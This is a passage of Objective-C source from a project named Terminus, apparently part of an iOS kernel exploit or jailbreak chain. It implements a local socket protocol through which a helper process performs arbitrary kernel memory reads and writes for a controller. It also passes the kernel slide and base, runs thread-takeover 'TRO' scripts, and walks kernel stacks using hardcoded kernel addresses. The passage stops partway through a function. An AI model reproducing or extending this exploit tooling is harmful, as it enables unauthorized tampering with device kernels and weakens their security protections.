// Part of Terminus, https://github.com/Revealer-team/Terminus
// Copyright (C) 2026 Terminus contributors. License: GPL-3.0.
// Modified for Terminus since 2026-12-26. See PROVENANCE.txt and
// LICENSE-Terminus-GPL-3.0.txt in Terminus/terminus.

#import "duo_worker_io.h"
#import "duo_milestone.h"
#import "krw_private.h"
#import "offsets_24a94425.h"
#import "krw.h"

#import <arpa/inet.h>
#import <errno.h>
#import <limits.h>
#import <mach/arm/thread_status.h>
#import <mach/exception_types.h>
#import <netinet/in.h>
#import <stdarg.h>
#import <stddef.h>
#import <string.h>
#import <sys/select.h>
#import <sys/socket.h>
#import <time.h>
#import <unistd.h>

static NSString *const RCDuoWorkerIOErrorDomain =
    @"com.0xjohnny.krw.duo-worker-io";
static const uint16_t kDuoWorkerIOPort = 47193;
static const uint64_t kDuoWorkerIOMagic = UINT64_C(0x44554f57494f3031);
static const uint64_t kDuoWorkerTROResultMagic =
    UINT64_C(0x44554f54524f5231);
static const uint64_t kDuoWorkerTROCommandMagic =
    UINT64_C(0x44554f54524f4331);

enum {
    RCDuoWorkerCommandTrigger = 1,
    RCDuoWorkerCommandRestore = 2,
    RCDuoWorkerCommandStart = 3,
};

typedef NS_ENUM(uint32_t, RCDuoWorkerOp) {
    RCDuoWorkerOpRead = 1,
    RCDuoWorkerOpWrite64 = 2,
    RCDuoWorkerOpMax64 = 3,
    RCDuoWorkerOpQuiesce = 4,
    RCDuoWorkerOpClose = 5,
    RCDuoWorkerOpTROScript = 6,
    RCDuoWorkerOpWrite = 7,
    RCDuoWorkerOpReadSessionBegin = 8,
    RCDuoWorkerOpReadSessionEnd = 9,
};

enum { kDuoWorkerMaxWrite = 0x200 };

static const uint64_t kDuoWorkerTROStackSlot = UINT64_C(0x128);
static const uint64_t kDuoWorkerTROMaskSlot = UINT64_C(0x138);

/* The kernel watchdog panics after about 91 seconds without watchdogd
 * checkins. Controller-side helper waits must stay well below that so a
 * stalled helper can return an error and quarantine the target instead of
 * leaving the device to the watchdog. */
static const unsigned kRCDuoWorkerHelperTimeoutMs = 45000;
static const unsigned kRCDuoWorkerScriptQuiesceTimeoutMs = 30000;
static const unsigned kRCDuoWorkerSocketTimeoutSeconds = 45;
static const unsigned kRCDuoWorkerListenerMaxRetries = 5;
static const unsigned kRCDuoWorkerListenerRetryDelayUs = 100000;

_Static_assert(sizeof(RCDuoTROPostWakePlan) == 64,
               "TRO post-wake plan wire layout changed");
_Static_assert(sizeof(RCDuoTROPlan) == 128, "TRO plan wire layout changed");
_Static_assert(sizeof(RCDuoTROResult) == 48, "TRO result wire layout changed");

typedef struct {
    uint64_t magic;
    uint8_t token[16];
    uint64_t slide;
    uint64_t base;
} RCDuoWorkerHello;

typedef struct {
    uint64_t magic;
    uint64_t slide;
    uint64_t base;
    uint32_t status;
    uint32_t reserved;
} RCDuoWorkerHelloReply;

typedef struct {
    uint64_t magic;
    uint64_t address;
    uint64_t value;
    uint32_t sequence;
    uint32_t operation;
    uint32_t length;
    uint32_t reserved;
} RCDuoWorkerRequest;

typedef struct {
    uint64_t magic;
    uint32_t sequence;
    int32_t status;
    uint32_t length;
    uint32_t reserved;
    uint8_t data[64];
} RCDuoWorkerReply;

typedef struct {
    uint64_t magic;
    uint32_t sequence;
    int32_t status;
    RCDuoTROResult result;
} RCDuoWorkerTROResultFrame;

typedef struct {
    uint64_t magic;
    uint32_t sequence;
    uint32_t command;
} RCDuoWorkerTROCommandFrame;

_Static_assert(sizeof(RCDuoWorkerTROResultFrame) == 64,
               "TRO result frame wire layout changed");
_Static_assert(sizeof(RCDuoWorkerTROCommandFrame) == 16,
               "TRO command frame wire layout changed");

static NSError *RCIOError(NSInteger code, NSString *message) {
    return [NSError errorWithDomain:RCDuoWorkerIOErrorDomain code:code
                          userInfo:@{NSLocalizedDescriptionKey: message}];
}

static uint8_t gRCDuoLocalToken[16];
static BOOL gRCDuoLocalTokenEnabled;
static RCDuoWorkerLogSink gRCDuoWorkerLogSink;
static _Atomic int gRCDuoWorkerServingClient;

void RCDuoWorkerIOSetLogSink(RCDuoWorkerLogSink sink) {
    gRCDuoWorkerLogSink = sink;
}

// Lifecycle events only: stderr alone never reaches chain-*.log, and callers
// outside Verbose mode had no visibility into worker startup or connect stalls.
static void RCIOLifecycleLog(const char *fmt, ...) {
    char line[512];
    va_list args;
    va_start(args, fmt);
    vsnprintf(line, sizeof(line), fmt, args);
    va_end(args);
    fprintf(stderr, "RC DUO WORKER_IO %s\n", line);
    RCDuoWorkerLogSink sink = gRCDuoWorkerLogSink;
    if (sink) sink(line);
}

void RCDuoWorkerIOPrepareLocalToken(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        arc4random_buf(gRCDuoLocalToken, sizeof(gRCDuoLocalToken));
    });
    gRCDuoLocalTokenEnabled = YES;
}

static BOOL RCIOParseToken(uint8_t token[16]) {
    NSArray<NSString *> *args = NSProcessInfo.processInfo.arguments;
    NSUInteger index = [args indexOfObject:@"--rc-token"];
    if (index == NSNotFound || index + 1 >= args.count) {
        if (!gRCDuoLocalTokenEnabled) return NO;
        memcpy(token, gRCDuoLocalToken, sizeof(gRCDuoLocalToken));
        return YES;
    }
    const char *hex = args[index + 1].UTF8String;
    if (!hex || strlen(hex) != 32) return NO;
    for (unsigned i = 0; i < 16; ++i) {
        unsigned value = 0;
        for (unsigned j = 0; j < 2; ++j) {
            char c = hex[2 * i + j];
            unsigned nibble = c >= '0' && c <= '9' ? (unsigned)(c - '0') :
                c >= 'a' && c <= 'f' ? (unsigned)(c - 'a' + 10) :
                c >= 'A' && c <= 'F' ? (unsigned)(c - 'A' + 10) : 16;
            if (nibble > 15) return NO;
            value = (value << 4) | nibble;
        }
        token[i] = (uint8_t)value;
    }
    return YES;
}

static BOOL RCIOTransfer(int fd, void *buffer, size_t size, BOOL writing) {
    uint8_t *bytes = buffer;
    size_t done = 0;
    while (done < size) {
        ssize_t count = writing ?
            send(fd, bytes + done, size - done, 0) :
            recv(fd, bytes + done, size - done, 0);
        if (count < 0 && errno == EINTR) continue;
        if (count <= 0) return NO;
        done += (size_t)count;
    }
    return YES;
}

static uint64_t RCIOMonotonicMilliseconds(void) {
    struct timespec now = {0};
    if (clock_gettime(CLOCK_MONOTONIC, &now) != 0) return 0;
    return (uint64_t)now.tv_sec * UINT64_C(1000) +
        (uint64_t)now.tv_nsec / UINT64_C(1000000);
}

static BOOL RCIOTransferTimedNonblocking(int fd, void *buffer, size_t size,
                                         BOOL writing, unsigned timeoutMs) {
    uint8_t *bytes = buffer;
    size_t done = 0;
    uint64_t started = RCIOMonotonicMilliseconds();
    while (done < size) {
        ssize_t count = writing ?
            send(fd, bytes + done, size - done, MSG_DONTWAIT) :
            recv(fd, bytes + done, size - done, MSG_DONTWAIT);
        if (count > 0) {
            done += (size_t)count;
            continue;
        }
        if (count == 0) return NO;
        if (errno == EINTR) continue;
        if (errno != EAGAIN && errno != EWOULDBLOCK) return NO;
        uint64_t now = RCIOMonotonicMilliseconds();
        if (!started || !now || now - started >= timeoutMs) return NO;
        usleep(10000);
    }
    return YES;
}

static void RCIOSetSocketOptions(int fd) {
    struct timeval timeout = {.tv_sec = kRCDuoWorkerSocketTimeoutSeconds};
    int noSigpipe = 1;
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &timeout, sizeof(timeout));
    setsockopt(fd, SOL_SOCKET, SO_NOSIGPIPE, &noSigpipe,
               sizeof(noSigpipe));
}

static struct sockaddr_in RCIOAddress(void) {
    struct sockaddr_in address = {0};
    address.sin_len = sizeof(address);
    address.sin_family = AF_INET;
    address.sin_port = htons(kDuoWorkerIOPort);
    address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    return address;
}

static BOOL RCIOExchange(RCDuoWorkerIO *io, RCDuoWorkerOp operation,
                          uint64_t address, uint64_t value,
                          void *output, size_t length,
                          int32_t *remoteStatus, NSError **error) {
    if (!io || io->fd < 0 || io->sequence == UINT32_MAX ||
        io->pendingScriptSequence != 0) {
        if (error) *error = RCIOError(1, @"worker I/O is disconnected");
        return NO;
    }
    if (operation == RCDuoWorkerOpRead && (!output || !length ||
        length > sizeof(((RCDuoWorkerReply *)0)->data))) {
        if (error) *error = RCIOError(2, @"invalid worker read length");
        return NO;
    }
    RCDuoWorkerRequest request = {
        .magic = kDuoWorkerIOMagic,
        .address = address,
        .value = value,
        .sequence = ++io->sequence,
        .operation = operation,
        .length = (uint32_t)length,
    };
    RCDuoWorkerReply reply = {0};
    BOOL exchanged =
        RCIOTransfer(io->fd, &request, sizeof(request), YES) &&
        RCIOTransfer(io->fd, &reply, sizeof(reply), NO);
    uint32_t expectedReplyLength =
        operation == RCDuoWorkerOpRead && reply.status == KRWStatusOK ?
            (uint32_t)length : 0;
    BOOL valid = exchanged && reply.magic == kDuoWorkerIOMagic &&
        reply.sequence == request.sequence &&
        reply.length == expectedReplyLength;
    if (remoteStatus)
        *remoteStatus = valid ? reply.status : KRWStatusInvalidArgument;
    if (!valid || reply.status != KRWStatusOK) {
        if (error) *error = RCIOError(
            valid ? reply.status : 3,
            [NSString stringWithFormat:
                @"worker op=%u seq=%u address=0x%016llx exchange=%d status=%d errno=%d",
                operation, request.sequence, address, exchanged,
                reply.status, errno]);
        return NO;
    }
    if (operation == RCDuoWorkerOpRead)
        memcpy(output, reply.data, length);
    return YES;
}

static BOOL RCIOExchangeRetried(RCDuoWorkerIO *io,
                                RCDuoWorkerOp operation,
                                uint64_t address, uint64_t value,
                                void *output, size_t length,
                                NSError **error) {
    NSError *attemptError = nil;
    for (unsigned attempt = 1; attempt <= 3; ++attempt) {
        int32_t remoteStatus = KRWStatusInvalidArgument;
        attemptError = nil;
        if (RCIOExchange(io, operation, address, value,
                         output, length, &remoteStatus,
                         &attemptError)) return YES;
        if (remoteStatus != KRWStatusPrimitiveFailed || attempt == 3)
            break;
        fprintf(stderr,
            "RC DUO WORKER_IO transient_retry op=%u address=0x%016llx attempt=%u remote_status=%d error_code=%ld error=%s\n",
            operation, address, attempt, remoteStatus,
            (long)attemptError.code,
            attemptError.localizedDescription.UTF8String ?: "unknown");
        NSError *drainError = nil;
        if (!RCIOExchange(io, RCDuoWorkerOpQuiesce, 0, 0,
                          NULL, 0, NULL, &drainError)) {
            attemptError = drainError;
            break;
        }
        usleep(100000);
    }
    if (error) *error = attemptError;
    return NO;
}

BOOL RCDuoWorkerIOConnect(RCDuoWorkerIO *io,
                          const _Atomic BOOL *expired,
                          NSError **error) {
    if (!io || !krw_duo_remotecall_milestone_is_supported() ||
        !krw_is_ready()) {
        if (error) *error = RCIOError(4, @"exact Duo KRW is not ready");
        return NO;
    }
    uint8_t token[16] = {0};
    if (!RCIOParseToken(token)) {
        if (error) *error = RCIOError(5, @"missing 128-bit worker token");
        return NO;
    }
    KRWInfo info = krw_info();
    if (io->fd >= 0) {
        shutdown(io->fd, SHUT_RDWR);
        close(io->fd);
    }
    *io = (RCDuoWorkerIO){
        .fd = -1,
        .slide = info.kernelSlide,
        .base = info.kernelBase,
    };
    struct sockaddr_in address = RCIOAddress();
    // In-process worker shares this process's already-initialized KRW; it only
    // needs to finish draining the previous client before accept(). External
    // --rc-token workers may still be running a cold KASLR scan, so keep a
    // longer ceiling for them. Both are bounded by a monotonic deadline and
    // report progress to the shareable log instead of failing silently.
    const uint64_t budgetMs = gRCDuoLocalTokenEnabled ? 45000 : 180000;
    const unsigned handshakeTimeoutMs = 8000;
    const uint64_t started = RCIOMonotonicMilliseconds();
    uint64_t lastProgressMs = started;
    RCIOLifecycleLog("connect_start budget_ms=%llu local=%d",
                     (unsigned long long)budgetMs,
                     gRCDuoLocalTokenEnabled ? 1 : 0);

    for (unsigned attempt = 1; ; ++attempt) {
        if (expired && atomic_load(expired)) {
            if (error) *error = RCIOError(8, @"worker connect was cancelled");
            return NO;
        }
        uint64_t now = RCIOMonotonicMilliseconds();
        uint64_t elapsedMs = now >= started ? now - started : 0;
        if (elapsedMs >= budgetMs) break;
        if (gRCDuoLocalTokenEnabled && RCDuoWorkerIOServerExited()) {
            RCIOLifecycleLog("connect_abort worker_server_exited=1");
            if (error) *error = RCIOError(7,
                @"Duo worker exited before accepting the connection; close "
                 "Samae and open it again");
            return NO;
        }

        int fd = socket(AF_INET, SOCK_STREAM, 0);
        if (fd < 0) {
            if (error) *error = RCIOError(7, @"worker socket create failed");
            return NO;
        }
        RCIOSetSocketOptions(fd);
        if (connect(fd, (struct sockaddr *)&address, sizeof(address)) == 0) {
            RCDuoWorkerHello hello = {
                .magic = kDuoWorkerIOMagic,
                .slide = info.kernelSlide,
                .base = info.kernelBase,
            };
            memcpy(hello.token, token, sizeof(token));
            RCDuoWorkerHelloReply reply = {0};
            BOOL exchanged =
                RCIOTransferTimedNonblocking(fd, &hello, sizeof(hello), YES,
                                             handshakeTimeoutMs) &&
                RCIOTransferTimedNonblocking(fd, &reply, sizeof(reply), NO,
                                             handshakeTimeoutMs);
            if (exchanged && reply.magic == kDuoWorkerIOMagic &&
                reply.status == 0 && reply.slide == info.kernelSlide &&
                reply.base == info.kernelBase) {
                io->fd = fd;
                RCIOLifecycleLog("connected=1 attempt=%u elapsed_ms=%llu",
                    attempt, (unsigned long long)(now >= started ? now - started : 0));
                return YES;
            }
            close(fd);
            if (attempt <= 3 || attempt % 5 == 0) {
                RCIOLifecycleLog(
                    "handshake retry=1 attempt=%u exchanged=%d status=%u "
                    "serving_client=%d elapsed_ms=%llu",
                    attempt, exchanged ? 1 : 0, reply.status,
                    atomic_load(&gRCDuoWorkerServingClient),
                    (unsigned long long)elapsedMs);
            }
            // Give the server time to reach accept() before reconnecting.
            usleep(500 * 1000);
        } else {
            int connectErr = errno;
            close(fd);
            now = RCIOMonotonicMilliseconds();
            if (now - lastProgressMs >= 5000) {
                lastProgressMs = now;
                RCIOLifecycleLog(
                    "connect_waiting attempt=%u errno=%d serving_client=%d "
                    "elapsed_ms=%llu",
                    attempt, connectErr,
                    atomic_load(&gRCDuoWorkerServingClient),
                    (unsigned long long)(now - started));
            }
            sleep(1);
        }
    }

    RCIOLifecycleLog("connect_timeout budget_ms=%llu",
                     (unsigned long long)budgetMs);
    if (error) *error = RCIOError(7, [NSString stringWithFormat:
        @"Duo worker did not accept the connection within %llu s (close "
         "Samae and open it again before retrying)",
        (unsigned long long)(budgetMs / 1000)]);
    return NO;
}

BOOL RCDuoWorkerIORead(RCDuoWorkerIO *io, uint64_t address,
                       void *output, size_t size, NSError **error) {
    uint8_t *bytes = output;
    size_t done = 0;
    while (done < size) {
        size_t remaining = size - done;
        size_t chunk = MIN(remaining,
            sizeof(((RCDuoWorkerReply *)0)->data));
        if (!RCIOExchangeRetried(
                io, RCDuoWorkerOpRead, address + done, 0,
                bytes + done, chunk, error)) return NO;
        done += chunk;
    }
    return size != 0;
}

BOOL RCDuoWorkerIOReadSessionBegin(RCDuoWorkerIO *io, NSError **error) {
    if (!io || io->fd < 0 || io->readSessionActive ||
        io->pendingScriptSequence) {
        if (error) *error = RCIOError(19,
            @"invalid worker read-session begin");
        return NO;
    }
    BOOL began = RCIOExchangeRetried(
        io, RCDuoWorkerOpReadSessionBegin, 0, 0, NULL, 0, error);
    if (began) io->readSessionActive = 1;
    return began;
}

BOOL RCDuoWorkerIOReadSessionEnd(RCDuoWorkerIO *io, NSError **error) {
    if (!io || io->fd < 0 || !io->readSessionActive ||
        io->pendingScriptSequence) {
        if (error) *error = RCIOError(20,
            @"invalid worker read-session end");
        return NO;
    }
    BOOL ended = RCIOExchange(
        io, RCDuoWorkerOpReadSessionEnd, 0, 0, NULL, 0, NULL, error);
    if (ended) io->readSessionActive = 0;
    return ended;
}

BOOL RCDuoWorkerIOWrite(RCDuoWorkerIO *io, uint64_t address,
                        const void *input, size_t size, NSError **error) {
    if (!io || io->fd < 0 || io->sequence == UINT32_MAX ||
        io->pendingScriptSequence ||
        !input || !size ||
        size > kDuoWorkerMaxWrite) {
        if (error) *error = RCIOError(15, @"invalid worker buffer write");
        return NO;
    }
    RCDuoWorkerRequest request = {
        .magic = kDuoWorkerIOMagic,
        .address = address,
        .sequence = ++io->sequence,
        .operation = RCDuoWorkerOpWrite,
        .length = (uint32_t)size,
    };
    RCDuoWorkerReply reply = {0};
    BOOL exchanged =
        RCIOTransfer(io->fd, &request, sizeof(request), YES) &&
        RCIOTransfer(io->fd, (void *)input, size, YES) &&
        RCIOTransfer(io->fd, &reply, sizeof(reply), NO);
    BOOL valid = exchanged && reply.magic == kDuoWorkerIOMagic &&
        reply.sequence == request.sequence && reply.length == 0;
    if (!valid || reply.status != KRWStatusOK) {
        if (error) *error = RCIOError(
            valid ? reply.status : 16,
            [NSString stringWithFormat:
                @"worker buffer write seq=%u address=0x%016llx length=%zu exchange=%d status=%d errno=%d",
                request.sequence, address, size, exchanged,
                reply.status, errno]);
        return NO;
    }
    return YES;
}

BOOL RCDuoWorkerIOWrite64(RCDuoWorkerIO *io, uint64_t address,
                          uint64_t value, NSError **error) {
    if (address & 7) {
        if (error) *error = RCIOError(8, @"unaligned worker exact write");
        return NO;
    }
    return RCIOExchangeRetried(
        io, RCDuoWorkerOpWrite64, address, value, NULL, 0, error);
}

BOOL RCDuoWorkerIOMax64(RCDuoWorkerIO *io, uint64_t address,
                        uint64_t value, NSError **error) {
    if (address & 7) {
        if (error) *error = RCIOError(9, @"unaligned worker max write");
        return NO;
    }
    return RCIOExchangeRetried(
        io, RCDuoWorkerOpMax64, address, value, NULL, 0, error);
}

BOOL RCDuoWorkerIOQuiesce(RCDuoWorkerIO *io, NSError **error) {
    if (io && io->fd < 0 && io->terminalScriptQuiesced) {
        fprintf(stderr,
            "RC DUO WORKER_IO quiesce=PASS source=terminal-script-state\n");
        return YES;
    }
    return RCIOExchange(io, RCDuoWorkerOpQuiesce, 0, 0,
                        NULL, 0, NULL, error);
}

BOOL RCDuoWorkerIOTROBegin(RCDuoWorkerIO *io,
                            const RCDuoTROPlan *plan, NSError **error) {
    if (!io || io->fd < 0 || io->sequence == UINT32_MAX ||
        io->pendingScriptSequence || !plan || plan->reserved) {
        if (error) *error = RCIOError(10, @"invalid TRO script session");
        return NO;
    }
    RCDuoWorkerRequest request = {
        .magic = kDuoWorkerIOMagic,
        .sequence = ++io->sequence,
        .operation = RCDuoWorkerOpTROScript,
        .length = sizeof(*plan),
    };
    fprintf(stderr, "RC DUO WORKER_IO script_send seq=%u state=begin\n",
            request.sequence);
    BOOL sent = RCIOTransferTimedNonblocking(
            io->fd, &request, sizeof(request), YES, 5000) &&
        RCIOTransferTimedNonblocking(
            io->fd, (void *)plan, sizeof(*plan), YES, 5000);
    fprintf(stderr, "RC DUO WORKER_IO script_send seq=%u sent=%d\n",
            request.sequence, sent);
    if (!sent) {
        if (error) *error = RCIOError(11, @"TRO script request send failed");
        return NO;
    }
    // The worker performs the owner store before this acknowledgement. A
    // missing acknowledgement therefore leaves the owned threads quarantined.
    io->pendingScriptSequence = request.sequence;
    RCDuoWorkerReply reply = {0};
    BOOL received = RCIOTransferTimedNonblocking(
        io->fd, &reply, sizeof(reply), NO,
        kRCDuoWorkerHelperTimeoutMs);
    fprintf(stderr,
        "RC DUO WORKER_IO script_owner_ack seq=%u received=%d status=%d mode=socket-frame errno=%d\n",
        request.sequence, received, reply.status, received ? 0 : errno);
    if (!received || reply.magic != kDuoWorkerIOMagic ||
        reply.sequence != request.sequence || reply.length != 0 ||
        reply.status != KRWStatusOK) {
        if (error) *error = RCIOError(12,
            @"TRO script owner store was not acknowledged");
        return NO;
    }
    return YES;
}

BOOL RCDuoWorkerIOTROFinish(RCDuoWorkerIO *io,
                             RCDuoTROResult *result, NSError **error) {
    if (!io || io->fd < 0 || !io->pendingScriptSequence || !result) {
        if (error) *error = RCIOError(13, @"TRO script is not pending");
        return NO;
    }
    uint32_t sequence = io->pendingScriptSequence;
    fprintf(stderr,
            "RC DUO WORKER_IO script_result_wait seq=%u mode=socket-frame nonblocking=1\n",
            sequence);
    RCDuoWorkerTROCommandFrame startFrame = {
        .magic = kDuoWorkerTROCommandMagic,
        .sequence = sequence,
        .command = RCDuoWorkerCommandStart,
    };
    BOOL startSent = RCIOTransferTimedNonblocking(
        io->fd, &startFrame, sizeof(startFrame), YES, 5000);
    fprintf(stderr,
        "RC DUO WORKER_IO script_start seq=%u sent=%d errno=%d\n",
        sequence, startSent, startSent ? 0 : errno);
    if (!startSent) {
        if (error) *error = RCIOError(13,
            @"TRO script start frame failed");
        return NO;
    }
    uint64_t started = RCIOMonotonicMilliseconds();
    RCDuoWorkerTROResultFrame frame = {0};
    BOOL received = RCIOTransferTimedNonblocking(
        io->fd, &frame, sizeof(frame), NO,
        kRCDuoWorkerHelperTimeoutMs);
    BOOL valid = received && frame.magic == kDuoWorkerTROResultMagic &&
        frame.sequence == sequence;
    int status = valid ? frame.status : KRWStatusPrimitiveFailed;
    if (valid) {
        *result = frame.result;
        BOOL postWake =
            (result->flags & RCDuoTROResultPostWakeArmed) != 0;
        io->terminalScriptQuiesced = !postWake &&
            (result->flags & RCDuoTROResultQuiesced) != 0;
        io->postWakeScriptSequence = postWake ? sequence : 0;
        io->postWakeTriggered = 0;
        io->pendingScriptSequence = 0;
        if (!postWake) {
            close(io->fd);
            io->fd = -1;
        }
    }
    uint64_t now = RCIOMonotonicMilliseconds();
    unsigned waitMs = started && now && now >= started ?
        (unsigned)MIN(now - started, UINT_MAX) : 0;
    fprintf(stderr,
        "RC DUO WORKER_IO script_result seq=%u mode=socket-frame valid=%d received=%d status=%d phase=%u flags=0x%x wait_ms=%u errno=%d\n",
        sequence, valid, received, status, valid ? result->phase : 0,
        valid ? result->flags : 0, waitMs, valid ? 0 : errno);
    if (!valid || status != KRWStatusOK) {
        if (error) *error = RCIOError(14, [NSString stringWithFormat:
            @"TRO script failed at phase %u status %d",
            valid ? result->phase : 0, status]);
        return NO;
    }
    return YES;
}

static BOOL RCIOSendPostWakeCommand(RCDuoWorkerIO *io, uint32_t command,
                                    NSError **error, NSString *label) {
    uint32_t sequence = io ? io->postWakeScriptSequence : 0;
    if (!io || io->fd < 0 || !sequence) {
        if (error) *error = RCIOError(18,
            [NSString stringWithFormat:@"%@ script is not pending", label]);
        return NO;
    }
    RCDuoWorkerTROCommandFrame frame = {
        .magic = kDuoWorkerTROCommandMagic,
        .sequence = sequence,
        .command = command,
    };
    BOOL sent = RCIOTransferTimedNonblocking(
        io->fd, &frame, sizeof(frame), YES, 5000);
    fprintf(stderr,
        "RC DUO WORKER_IO post_wake_command label=%s seq=%u command=%u sent=%d mode=socket-frame errno=%d\n",
        label.UTF8String ?: "unknown", sequence, command, sent,
        sent ? 0 : errno);
    if (!sent) {
        if (error) *error = RCIOError(20, [NSString stringWithFormat:
            @"%@ command frame failed", label]);
        return NO;
    }
    return YES;
}

static BOOL RCIOWaitPostWakeCompletion(RCDuoWorkerIO *io,
                                       uint32_t expectedPhase,
                                       uint32_t requiredFlags,
                                       NSError **error,
                                       NSString *label) {
    uint32_t sequence = io ? io->postWakeScriptSequence : 0;
    if (!io || io->fd < 0 || !sequence) {
        if (error) *error = RCIOError(18,
            [NSString stringWithFormat:@"%@ script is not pending", label]);
        return NO;
    }
    uint64_t started = RCIOMonotonicMilliseconds();
    RCDuoWorkerTROResultFrame frame = {0};
    BOOL received = RCIOTransferTimedNonblocking(
        io->fd, &frame, sizeof(frame), NO,
        kRCDuoWorkerHelperTimeoutMs);
    BOOL valid = received && frame.magic == kDuoWorkerTROResultMagic &&
        frame.sequence == sequence && frame.result.phase == expectedPhase;
    int status = valid ? frame.status : KRWStatusPrimitiveFailed;
    uint32_t flags = valid ? frame.result.flags : 0;
    uint64_t now = RCIOMonotonicMilliseconds();
    unsigned waitMs = started && now && now >= started ?
        (unsigned)MIN(now - started, UINT_MAX) : 0;
    fprintf(stderr,
        "RC DUO WORKER_IO post_wake_result label=%s seq=%u valid=%d received=%d status=%d phase=%u flags=0x%x wait_ms=%u errno=%d\n",
        label.UTF8String ?: "unknown", sequence, valid, received, status,
        valid ? frame.result.phase : 0, flags, waitMs,
        valid ? 0 : errno);
    if (!valid || status != KRWStatusOK ||
        (flags & requiredFlags) != requiredFlags) {
        if (error) *error = RCIOError(19, [NSString stringWithFormat:
            @"%@ failed at phase %u status %d flags 0x%x",
            label, valid ? frame.result.phase : 0, status, flags]);
        return NO;
    }
    return YES;
}

BOOL RCDuoWorkerIOTROTrigger(RCDuoWorkerIO *io, NSError **error) {
    if (!io || io->fd < 0 || !io->postWakeScriptSequence ||
        io->postWakeTriggered) {
        if (error) *error = RCIOError(18,
            @"post-wake trigger script is not armed");
        return NO;
    }
    if (!RCIOSendPostWakeCommand(
            io, RCDuoWorkerCommandTrigger, error, @"trigger")) return NO;
    BOOL passed = RCIOWaitPostWakeCompletion(
        io, 8, RCDuoTROResultTriggered | RCDuoTROResultQuiesced,
        error, @"trigger");
    if (passed) io->postWakeTriggered = 1;
    return passed;
}

BOOL RCDuoWorkerIOTRORestore(RCDuoWorkerIO *io, NSError **error) {
    if (!io || io->fd < 0 || !io->postWakeScriptSequence) {
        if (error) *error = RCIOError(18,
            @"post-wake restore script is not armed");
        return NO;
    }
    if (!RCIOSendPostWakeCommand(
            io, RCDuoWorkerCommandRestore, error, @"restore")) return NO;
    BOOL passed = RCIOWaitPostWakeCompletion(
        io, 9, RCDuoTROResultRestored | RCDuoTROResultQuiesced,
        error, @"restore");
    if (passed) {
        io->terminalScriptQuiesced = 1;
        io->postWakeScriptSequence = 0;
        io->postWakeTriggered = 0;
    }
    return passed;
}

void RCDuoWorkerIOClose(RCDuoWorkerIO *io) {
    if (!io) return;
    if (io->fd >= 0) {
        if (io->readSessionActive && !io->pendingScriptSequence &&
            !io->postWakeScriptSequence) {
            RCDuoWorkerIOReadSessionEnd(io, NULL);
        }
        if (!io->pendingScriptSequence && !io->postWakeScriptSequence)
            RCIOExchange(io, RCDuoWorkerOpClose, 0, 0,
                         NULL, 0, NULL, NULL);
        // Always close: never leave a half-closed descriptor in a reused
        // session struct where a later start overwrites fd with -1.
        close(io->fd);
    }
    *io = (RCDuoWorkerIO){ .fd = -1 };
}

void RCDuoWorkerIOAbort(RCDuoWorkerIO *io) {
    if (!io) return;
    if (io->fd >= 0) {
        shutdown(io->fd, SHUT_RDWR);
        close(io->fd);
    }
    *io = (RCDuoWorkerIO){ .fd = -1 };
}

static BOOL RCIOIsKernelPointer(uint64_t value) {
    return RCDuoWorkerIsKernelPointer(value);
}

static uint64_t RCIOPointerForAccess(uint64_t raw) {
    return RCDuoWorkerCanonicalizePointer(raw);
}

// Upstream krw_init now leaves a verified socket carrier active on every
// accepted target. The legacy worker must not open a temporary ANE bulk
// overlay on top of that carrier: the read session is a no-op and the old max
// write (which requires an active bulk session) is replaced by an exact write.
static int RCIOReadSessionBegin(void) {
    return krw_uses_socket_carrier() ? KRWStatusOK
                                     : krw_kread_bulk_session_begin();
}

static int RCIOReadSessionEnd(void) {
    return krw_uses_socket_carrier() ? KRWStatusOK
                                     : krw_kread_bulk_session_end();
}

static int RCIOKmax64(uint64_t address, uint64_t value) {
    return krw_uses_socket_carrier() ?
        krw_kwrite64_exact(address, value) :
        krw_kmax64(address, value);
}

// TRO-script writes run while the helper owns the dummy thread's mutex and the
// target's kernel stack is blocked. Keep these on the ANE exact path; only the
// normal worker RPC uses the fast socket-backed exact write.
static int RCIOKmax64Blocked(uint64_t address, uint64_t value) {
    return krw_uses_socket_carrier() ?
        krw_kwrite64_exact_blocked(address, value) :
        krw_kmax64(address, value);
}

static BOOL RCIOWorkerRead64(uint64_t address, uint64_t *value,
                             const char *phase) {
    fprintf(stderr,
        "RC DUO WORKER_IO script_read phase=%s address=0x%016llx state=begin\n",
        phase, address);
    int status = krw_kreadbuf(address, value, sizeof(*value));
    fprintf(stderr,
        "RC DUO WORKER_IO script_read phase=%s address=0x%016llx state=done status=%d value=0x%016llx\n",
        phase, address, status, status == KRWStatusOK ? *value : 0);
    return status == KRWStatusOK;
}

static uint64_t RCIOWorkerA13TROSlot(uint64_t kstack, uint64_t slide,
                                     uint64_t expectedTro) {
    if (KRWDuoRemoteCallCurrentTarget() !=
            KRWDuoRemoteCallTarget24B156A13 ||
        !RCIOIsKernelPointer(kstack)) return 0;
    uint64_t fpRaw = 0, spRaw = 0;
    if (!RCIOWorkerRead64(kstack + 0x50, &fpRaw, "a13-tro-fp") ||
        !RCIOWorkerRead64(kstack + 0x60, &spRaw, "a13-tro-sp")) return 0;
    uint64_t fp = RCIOPointerForAccess(fpRaw);
    uint64_t sp = RCIOPointerForAccess(spRaw);
    if (RCIOIsKernelPointer(fp) && RCIOIsKernelPointer(sp) &&
        fp > sp && fp < kstack) {
        uint64_t wantLr = 0xfffffff00a20938cULL + slide;
        for (int i = 0; i < 20; ++i) {
            if (!RCIOIsKernelPointer(fp) || fp <= sp || fp >= kstack) break;
            uint64_t prevRaw = 0, lrRaw = 0;
            if (!RCIOWorkerRead64(fp, &prevRaw, "a13-tro-frame-fp") ||
                !RCIOWorkerRead64(fp + 8, &lrRaw, "a13-tro-frame-lr")) break;
            uint64_t prev = RCIOPointerForAccess(prevRaw);
            uint64_t lr = RCIOPointerForAccess(lrRaw);
            if (lr == wantLr) return fp - 0x48;
            if (prev == fp) break;
            fp = prev;
        }
    }
    uint64_t saved = 0;
    if (RCIOWorkerRead64(kstack + 0x40, &saved, "a13-tro-saved-x27") &&
        expectedTro != 0 && RCIOPointerForAccess(saved) == expectedTro) {
        return kstack + 0x40;
    }
    return 0;
}

static BOOL RCIOWorkerSendResultFrame(int client, uint32_t sequence,
                                      int status,
                                      const RCDuoTROResult *result,
                                      BOOL terminal) {
